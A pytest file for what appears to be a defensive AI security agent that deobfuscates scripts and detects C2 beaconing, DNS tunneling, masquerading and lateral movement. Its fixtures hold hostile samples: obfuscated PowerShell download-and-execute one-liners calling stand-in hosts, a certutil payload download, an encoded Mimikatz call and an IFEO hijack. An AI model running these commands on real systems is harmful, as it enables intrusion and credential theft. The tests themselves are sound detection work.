"""Comprehensive unit and integration tests for all 7 GlobalBan AI Agent Cybersecurity Skills."""

from __future__ import annotations

import base64
import gzip
import json
from datetime import datetime, timedelta, timezone
from pathlib import Path

from globalban.agent.assistant import NaturalLanguageAgent
from globalban.agent.router import choose_tools
from globalban.agent.runtime import AgentRuntime
from globalban.agent.skills import (
    SKILL_SPECS,
    SOCFeedbackLearner,
    build_skill_registry,
    deobfuscate_command,
    run_ad_lateral_hunter_skill,
    run_dfir_timeline_exporter_skill,
    run_network_c2_analyzer_skill,
    run_process_lineage_forensics_skill,
    run_script_deobfuscator_skill,
    select_relevant_skills,
    validate_dynamic_sigma_rule,
)
from globalban.audit.logger import AuditLogger
from globalban.detection.dynamic_sigma import DynamicSigmaEngine, DynamicSigmaRule
from globalban.models.events import WindowsEvent


# ── Skill 1: Sigma Rule Backtesting & Anti-Poisoning Validator ─────────────────
def test_skill1_sigma_rule_validator_blocks_poisoning_and_backtests_baseline(tmp_path: Path) -> None:
    clean_baseline = [
        {
            "event_id": 4688,
            "fields": {
                "NewProcessName": "C:\\Windows\\System32\\powershell.exe",
                "ParentProcessName": "C:\\Windows\\explorer.exe",
                "CommandLine": "powershell.exe Get-Process",
            },
        },
        {
            "event_id": 4688,
            "fields": {
                "NewProcessName": "C:\\Windows\\System32\\robocopy.exe",
                "ParentProcessName": "C:\\Windows\\System32\\svchost.exe",
                "CommandLine": "robocopy.exe D:\\Work E:\\Backup /MIR",
            },
        },
    ]

    # 1. Over-broad rule matching bare powershell.exe without context -> rejected as poisoning
    broad_rule = DynamicSigmaRule(
        id="sigma-poison-test",
        title="Overbroad PowerShell",
        mitre_technique="T1059.001",
        tactic="execution",
        level="high",
        event_ids=(4688, 1),
        image_contains=("powershell.exe",),
    )
    rep_poison = validate_dynamic_sigma_rule(broad_rule, baseline_events=clean_baseline)
    assert rep_poison.approved_for_hot_reload is False
    assert rep_poison.status == "rejected_poisoning"
    assert rep_poison.projected_fp_count == 1

    # 2. Broad rule that can be automatically tightened from the attack event -> tightened & approved
    attack_ev = [
        {
            "event_id": 4688,
            "fields": {
                "NewProcessName": "C:\\Windows\\System32\\robocopy.exe",
                "ParentProcessName": "C:\\Windows\\System32\\wbem\\wmiprvse.exe",
                "CommandLine": "robocopy.exe C:\\Finance C:\\Users\\Public\\staging /E",
            },
        }
    ]
    broad_robo = DynamicSigmaRule(
        id="sigma-broad-robo",
        title="Broad Robocopy",
        mitre_technique="T1074.001",
        tactic="collection",
        level="high",
        event_ids=(4688, 1),
        image_contains=("robocopy.exe",),
    )
    rep_tight = validate_dynamic_sigma_rule(
        broad_robo,
        baseline_events=clean_baseline,
        attack_events=attack_ev,
    )
    assert rep_tight.approved_for_hot_reload is True
    assert rep_tight.status == "tightened_and_approved"
    assert rep_tight.tightened_rule is not None
    assert rep_tight.projected_fp_count == 0

    # 3. Rule that causes FP on baseline and cannot be tightened -> pending_human_review in DynamicSigmaEngine
    engine = DynamicSigmaEngine(rules_path=tmp_path / "dyn.yml")
    benign_like_attack = [
        {
            "event_id": 4688,
            "fields": {
                "NewProcessName": "C:\\Windows\\System32\\powershell.exe",
                "ParentProcessName": "C:\\Windows\\explorer.exe",
                "CommandLine": "powershell.exe Get-Process",
            },
        }
    ]
    created = engine.auto_generate_rule_from_anomaly(
        case_id="fp-trigger-case",
        technique_id="T1059.001",
        technique_name="Benign Collision",
        events=benign_like_attack,
        baseline_events=clean_baseline,
        persist=False,
    )
    assert created is None
    assert "sigma-dyn-auto-fp-trigger-case" in engine.pending_rules


# ── Skill 2: Multi-Layer PowerShell & CMD De-obfuscator ────────────────────────
def test_skill2_script_deobfuscator_unwraps_backticks_carets_format_char_gzip_and_bxor() -> None:
    # 1. Backticks + string concatenation + format operator
    cmd1 = """powershell.exe -c "(&('{1}{0}' -f 'ex','i') ((New-Object Net.WebClient).'Dow'+'nload'+'String'('http://198.51.100.7/stager.ps1')))" """
    res1 = deobfuscate_command(cmd1)
    assert res1.is_obfuscated is True
    assert "powershell_format_operator" in res1.techniques_detected
    assert "string_concatenation" in res1.techniques_detected
    assert "remote_payload_download_and_execute" in res1.semantic_intents
    assert "http://198.51.100.7/stager.ps1" in res1.extracted_iocs["urls"]
    assert "T1027" in res1.mitre_techniques

    # 2. CMD caret evasion + backticks
    cmd2 = "c^m^d.exe /c p^o^w^e^r^s^h^e^l^l I`E`X (New-Object Net.WebClient).D`ownloadString('http://203.0.113.99/a.ps1')"
    res2 = deobfuscate_command(cmd2)
    assert "cmd_caret_evasion" in res2.techniques_detected
    assert "powershell_backtick_evasion" in res2.techniques_detected
    assert "203.0.113.99" in res2.extracted_iocs["ips"]

    # 3. GZipStream + Base64 nested payload
    inner_script = "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://198.51.100.7/shell.ps1')"
    gz_b64 = base64.b64encode(gzip.compress(inner_script.encode("utf-8"))).decode("ascii")
    cmd3 = f"powershell.exe -c \"[IO.Compression.GzipStream]::new([IO.MemoryStream][Convert]::FromBase64String('{gz_b64}'))\""
    res3 = deobfuscate_command(cmd3)
    assert "base64_gzip_stream" in res3.techniques_detected
    assert "remote_payload_download_and_execute" in res3.semantic_intents
    assert any("shell.ps1" in p["decoded"] for p in res3.decoded_payloads)

    # 4. [char[]] and -bxor decoding
    xor_key = 0x2A
    xor_bytes = ",".join(str(ord(c) ^ xor_key) for c in "Invoke-Mimikatz")
    cmd4 = f"powershell -c \"({xor_bytes}) | % {{ [char]($_ -bxor 0x2A) }}\""
    res4 = deobfuscate_command(cmd4)
    assert "bxor_encoding" in res4.techniques_detected
    assert "credential_dumping" in res4.semantic_intents

    # 5. Skill wrapper check
    skill_out = run_script_deobfuscator_skill(command_line=cmd3)
    assert skill_out["obfuscated_commands_count"] == 1
    assert skill_out["risk_boost"] >= 25


# ── Skill 3: Process Lineage & Masquerading Forensics ──────────────────────────
def test_skill3_process_lineage_forensics_detects_masquerading_and_abnormal_parents() -> None:
    now = datetime(2026, 12, 1, 10, 0, tzinfo=timezone.utc)
    events = [
        # Office macro spawning PowerShell via PID ancestry
        WindowsEvent(
            timestamp=now,
            event_id=1,
            provider="Sysmon",
            host="WS-OFFICE-01",
            fields={
                "ProcessId": "2000",
                "ParentProcessId": "1000",
                "Image": "C:\\Program Files\\Microsoft Office\\WINWORD.EXE",
                "ParentImage": "C:\\Windows\\explorer.exe",
            },
        ),
        WindowsEvent(
            timestamp=now + timedelta(seconds=2),
            event_id=1,
            provider="Sysmon",
            host="WS-OFFICE-01",
            fields={
                "ProcessId": "2001",
                "ParentProcessId": "2000",
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "ParentImage": "C:\\Program Files\\Microsoft Office\\WINWORD.EXE",
            },
        ),
        # Masquerading svchost.exe from C:\Users\Public + wrong parent
        WindowsEvent(
            timestamp=now + timedelta(seconds=5),
            event_id=4688,
            provider="Security",
            host="WS-OFFICE-01",
            fields={
                "ProcessId": "2005",
                "ParentProcessId": "2001",
                "NewProcessName": "C:\\Users\\Public\\svchost.exe",
                "ParentProcessName": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            },
        ),
        # Typosquatting scvhost.exe + double extension invoice.pdf.exe
        {
            "event_id": 4688,
            "host": "WS-OFFICE-01",
            "fields": {
                "NewProcessName": "C:\\Users\\Public\\scvhost.exe",
                "ParentProcessName": "C:\\Windows\\explorer.exe",
            },
        },
        {
            "event_id": 4688,
            "host": "WS-OFFICE-01",
            "fields": {
                "NewProcessName": "C:\\Users\\Alice\\Downloads\\invoice.pdf.exe",
                "ParentProcessName": "C:\\Windows\\explorer.exe",
            },
        },
    ]

    report = run_process_lineage_forensics_skill(events=events)
    anomaly_types = {a["type"] for a in report["anomalies"]}
    assert "office_or_pdf_spawning_shell_or_lolbin" in anomaly_types
    assert "system_binary_path_masquerading" in anomaly_types
    assert "abnormal_system_process_parent" in anomaly_types
    assert "process_name_typosquatting" in anomaly_types
    assert "double_extension_masquerading" in anomaly_types
    assert "T1036.005" in report["mitre_techniques"]
    assert "T1566.001" in report["mitre_techniques"]
    assert report["risk_boost"] >= 35
    assert any("winword.exe -> powershell.exe" in c for c in report["lineage_chains"])


# ── Skill 4: Network C2 Beaconing & DNS Tunneling Analyzer ─────────────────────
def test_skill4_network_c2_analyzer_detects_beaconing_dns_tunneling_and_offline_iocs() -> None:
    base_ts = datetime(2026, 12, 1, 2, 0, 0, tzinfo=timezone.utc)
    # Periodic C2 beaconing every 30s (+- 1s jitter) to suspicious port 50050
    beacon_events = [
        {
            "timestamp": (base_ts + timedelta(seconds=i * 30 + (i % 2))).isoformat(),
            "event_id": 3,
            "host": "WS-01",
            "fields": {
                "Image": "C:\\Users\\Public\\updater.exe",
                "DestinationIp": "198.51.100.7",
                "DestinationPort": "50050",
            },
        }
        for i in range(5)
    ]
    # High-entropy DNS tunneling queries (Sysmon 22)
    dns_events = [
        {
            "timestamp": (base_ts + timedelta(seconds=10 + i)).isoformat(),
            "event_id": 22,
            "host": "WS-01",
            "fields": {
                "Image": "C:\\Windows\\System32\\powershell.exe",
                "QueryName": f"a8f9k2m7x4p9q1z{i}w3r6t8y2u5v0b4n9c1.exfil.attacker.xyz",
            },
        }
        for i in range(5)
    ]

    report = run_network_c2_analyzer_skill(events=beacon_events + dns_events)
    assert len(report["beaconing_alerts"]) >= 1
    assert report["beaconing_alerts"][0]["jitter_cv"] <= 0.25
    assert len(report["dns_tunneling_alerts"]) >= 1
    assert len(report["offline_ioc_matches"]) >= 2
    assert "T1071.001" in report["mitre_techniques"]
    assert "T1071.004" in report["mitre_techniques"]
    assert report["risk_boost"] >= 35


# ── Skill 5: AD Credential Access, Lateral Movement & Persistence Hunter ───────
def test_skill5_ad_lateral_hunter_detects_lsass_kerberoast_lateral_wmi_and_ifeo() -> None:
    events = [
        # Sysmon 10 LSASS memory read with GrantedAccess 0x1010 & UNKNOWN calltrace
        {
            "event_id": 10,
            "host": "DC-01",
            "fields": {
                "SourceImage": "C:\\Users\\Public\\procdump64.exe",
                "TargetImage": "C:\\Windows\\System32\\lsass.exe",
                "GrantedAccess": "0x1010",
                "CallTrace": "C:\\Windows\\SYSTEM32\\ntdll.dll+9c504|UNKNOWN(000001A2F0001234)",
            },
        },
        # Kerberoasting Event 4769 RC4 0x17
        {
            "event_id": 4769,
            "host": "DC-01",
            "username": "user_vanphong",
            "fields": {
                "TargetUserName": "user_vanphong",
                "ServiceName": "MSSQLSvc/sql01.corp.local:1433",
                "TicketEncryptionType": "0x17",
            },
        },
        # Lateral movement chain: 4624 Type 3 + 5140 ADMIN$ + 7045 PSEXESVC
        {
            "event_id": 4624,
            "host": "SRV-APP-01",
            "username": "admin_ops",
            "fields": {"LogonType": "3", "IpAddress": "10.10.20.55", "TargetUserName": "admin_ops"},
        },
        {
            "event_id": 5140,
            "host": "SRV-APP-01",
            "username": "admin_ops",
            "fields": {"ShareName": "\\\\*\\ADMIN$", "IpAddress": "10.10.20.55"},
        },
        {
            "event_id": 7045,
            "host": "SRV-APP-01",
            "fields": {"ServiceName": "PSEXESVC", "ImagePath": "%SystemRoot%\\PSEXESVC.exe"},
        },
        # WMI Event Subscription (Sysmon 20) & IFEO Debugger Hijack (Sysmon 13)
        {
            "event_id": 20,
            "host": "SRV-APP-01",
            "fields": {"Name": "EvilConsumer", "Consumer": "CommandLineEventConsumer"},
        },
        {
            "event_id": 13,
            "host": "SRV-APP-01",
            "fields": {
                "TargetObject": "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\sethc.exe\\Debugger",
                "Details": "C:\\Windows\\System32\\cmd.exe",
            },
        },
    ]

    report = run_ad_lateral_hunter_skill(events=events)
    found_types = {f["type"] for f in report["findings"]}
    assert "lsass_memory_access_sysmon10" in found_types
    assert "kerberoasting_rc4_tgs_request" in found_types
    assert "smb_admin_share_access" in found_types
    assert "psexec_or_smbexec_service_install" in found_types
    assert "wmi_event_subscription_persistence" in found_types
    assert "ifeo_debugger_hijack" in found_types
    assert report["lateral_movement_chain_detected"] is True
    for tid in ("T1003.001", "T1558.003", "T1021.002", "T1569.002", "T1546.003", "T1546.012"):
        assert tid in report["mitre_techniques"]


# ── Skill 6: Human-in-the-Loop SOC Feedback Learner ────────────────────────────
def test_skill6_soc_feedback_learner_scoped_ttl_and_critical_invariants(tmp_path: Path) -> None:
    store_file = tmp_path / "soc-exceptions.jsonl"
    audit_file = tmp_path / "audit.jsonl"
    learner = SOCFeedbackLearner(store_path=store_file, audit_logger=AuditLogger(audit_file))

    # 1. Hard invariant blocks suppressing critical indicators (LSASS / Event 1102 / T1003.001)
    blocked_rule, blocked_msg = learner.add_exception(
        host="WS-01",
        username="it_admin",
        image="rundll32.exe",
        command_pattern="comsvcs.dll MiniDump",
        reason="Attempt to suppress LSASS dump",
    )
    assert blocked_rule is None
    assert "CHÍNH SÁCH AN NINH" in blocked_msg

    # 2. Valid scoped exception for authorized IT backup script
    rule, ok_msg = learner.add_exception(
        host="SRV-BACKUP",
        username="svc_backup",
        image="robocopy.exe",
        command_pattern="D:\\Data \\\\NAS\\Archive",
        reason="Authorized Sunday 02:00 IT backup job",
        analyst="soc_lead",
        ttl_days=30,
    )
    assert rule is not None
    assert "EXC-" in ok_msg
    assert audit_file.exists()

    # 3. Matching benign event is suppressed
    matching_ev = [
        {
            "event_id": 4688,
            "host": "SRV-BACKUP",
            "username": "svc_backup",
            "fields": {
                "NewProcessName": "C:\\Windows\\System32\\robocopy.exe",
                "CommandLine": "robocopy.exe D:\\Data \\\\NAS\\Archive /MIR",
            },
        }
    ]
    eval_match = learner.evaluate_events(matching_ev)
    assert eval_match["suppressed"] is True

    # 4. Event 1102 (Security Log Cleared) is NEVER suppressed even on the same host/user
    log_clear_ev = [{"event_id": 1102, "host": "SRV-BACKUP", "username": "svc_backup", "fields": {}}]
    eval_crit = learner.evaluate_events(log_clear_ev)
    assert eval_crit["suppressed"] is False
    assert eval_crit["blocked_by_invariant"] is True

    # 5. Revoking exception stops suppression
    assert learner.revoke_exception(rule.exception_id, analyst="soc_lead") is True
    assert learner.evaluate_events(matching_ev)["suppressed"] is False


# ── Skill 7: DFIR Timeline, MITRE ATT&CK Navigator & STIX 2.1 Exporter ─────────
def test_skill7_dfir_timeline_exporter_generates_mermaid_navigator_and_stix(tmp_path: Path) -> None:
    events = [
        {
            "timestamp": "2026-12-01T02:10:00Z",
            "event_id": 4624,
            "event_record_id": "7001",
            "host": "WS-01",
            "username": "user_vanphong",
            "fields": {"IpAddress": "198.51.100.45", "TargetLogonId": "0xabc123"},
        },
        {
            "timestamp": "2026-12-01T02:10:15Z",
            "event_id": 4688,
            "event_record_id": "7002",
            "host": "WS-01",
            "username": "user_vanphong",
            "fields": {
                "NewProcessName": "C:\\Windows\\System32\\certutil.exe",
                "CommandLine": "certutil.exe -urlcache -f http://198.51.100.45/drop.exe C:\\Users\\Public\\drop.exe",
            },
        },
        {
            "timestamp": "2026-12-01T02:11:00Z",
            "event_id": 4698,
            "event_record_id": "7003",
            "host": "WS-01",
            "username": "user_vanphong",
            "fields": {"TaskName": "\\Microsoft\\SyncPersist"},
        },
    ]

    result = run_dfir_timeline_exporter_skill(
        events=events,
        incident_name="RedTeam-Case-01",
        mitre_techniques=("T1078", "T1105", "T1053.005"),
        risk_score=95,
        export_dir=tmp_path / "dfir_out",
    )
    assert result["timeline_steps_count"] == 3
    assert result["mermaid_diagram"].startswith("flowchart LR")
    assert "S1 --> S2" in result["mermaid_diagram"]
    assert result["mitre_navigator_layer"]["domain"] == "enterprise-attack"
    nav_ids = {t["techniqueID"] for t in result["mitre_navigator_layer"]["techniques"]}
    assert {"T1078", "T1105", "T1053.005"} <= nav_ids
    assert result["stix_bundle"]["type"] == "bundle"
    assert any(obj["type"] == "indicator" for obj in result["stix_bundle"]["objects"])
    for path_str in result["exported_files"].values():
        assert Path(path_str).exists()


# ── End-to-End Integration: Router + Runtime + ReAct + Assistant ───────────────
def test_all_seven_skills_integrated_in_agent_runtime_router_and_assistant(tmp_path: Path) -> None:
    assert len(SKILL_SPECS) == 7

    # 1. Progressive disclosure selects only relevant skills for DNS + C2 events
    c2_event = WindowsEvent(
        timestamp=datetime(2026, 12, 1, 3, 0, tzinfo=timezone.utc),
        event_id=22,
        provider="Sysmon",
        host="WS-02",
        fields={
            "Image": "C:\\Users\\Public\\beacon.exe",
            "QueryName": "x9k2m8p4q7r1w5v3z6n0b8c2d4f6g8.exfil.attacker.xyz",
        },
    )
    plan = choose_tools((c2_event,), risk_score=40)
    assert "network_c2_analyzer" in plan.skills
    assert "T1071.004" in plan.mitre_attack

    # 2. AgentRuntime executes skill directly in ReAct loop & synthesizes skill boost
    run = AgentRuntime().run_react_loop(
        "Investigate suspicious high-entropy DNS tunneling on WS-02",
        events=(c2_event,),
        soc_exception_path=tmp_path / "empty_exc.jsonl",
        risk_score=35,
    )
    assert run.detection_verdict is not None
    assert run.detection_verdict.is_anomaly is True
    assert run.detection_verdict.final_score >= 70
    assert "network_c2_analyzer" in run.detection_verdict.skills_used
    assert "T1071.004" in run.detection_verdict.mitre_techniques

    # 3. Scripted LLM can explicitly invoke a skill by name in ReAct Thought -> Action -> Observation
    llm_replies = iter(
        [
            '{"thought": "Run DNS/C2 network analyzer skill.", "action": "network_c2_analyzer", "action_input": {}}',
            '{"thought": "Export DFIR timeline.", "action": "dfir_timeline_exporter", "action_input": {"incident_name": "DNS-Exfil"}}',
            '{"thought": "Evidence complete.", "action": "FINAL_ANSWER", "action_input": {}, "final_answer": "Confirmed DNS tunneling."}',
        ]
    )
    llm_run = AgentRuntime().run_react_loop(
        "Investigate DNS tunneling and export DFIR timeline",
        events=(c2_event,),
        soc_exception_path=tmp_path / "empty_exc.jsonl",
        llm_step_fn=lambda _msgs: next(llm_replies),
        max_steps=4,
        risk_score=40,
    )
    assert [s.action for s in llm_run.react_steps] == ["network_c2_analyzer", "dfir_timeline_exporter"]
    assert all(r.ok for r in llm_run.results)

    # 4. NaturalLanguageAgent exposes all 7 learned skills, SOC exception learning, and DFIR export
    alerts_file = tmp_path / "alerts.jsonl"
    alerts_file.write_text(
        json.dumps(
            {
                "timestamp": "2026-12-01T02:15:00Z",
                "event": "LIVE_ALERT",
                "event_record_id": "88001",
                "score": 90,
                "severity": "CRITICAL",
                "host": "WS-02",
                "username": "user_vanphong",
                "event_ids": [4688],
                "reasons": ["certutil -urlcache download"],
            }
        ),
        encoding="utf-8",
    )
    assistant = NaturalLanguageAgent(
        alerts_path=alerts_file,
        audit_path=tmp_path / "audit.jsonl",
        baseline_path=tmp_path / "baseline.json",
        soc_exceptions_path=tmp_path / "soc-exc.jsonl",
    )
    assert len(assistant.list_learned_skills()) == 7

    cap_resp = assistant.ask("AI Agent có những công cụ và kỹ năng gì?")
    assert "7 Cybersecurity Skills" in cap_resp.answer
    assert "sigma_rule_validator" in cap_resp.answer
    assert "dfir_timeline_exporter" in cap_resp.answer

    dfir_out = assistant.export_dfir_report(incident_name="Demo-Export", export_dir=tmp_path / "exports")
    assert dfir_out["mitre_navigator_layer"]["domain"] == "enterprise-attack"
    assert Path(dfir_out["exported_files"]["mitre_navigator_layer"]).exists()

    # Skill registry sanity check
    reg = build_skill_registry(events=(c2_event,), soc_exception_path=tmp_path / "empty_exc.jsonl")
    assert len(reg.specs()) == 7
    assert "network_c2_analyzer" in select_relevant_skills((c2_event,))
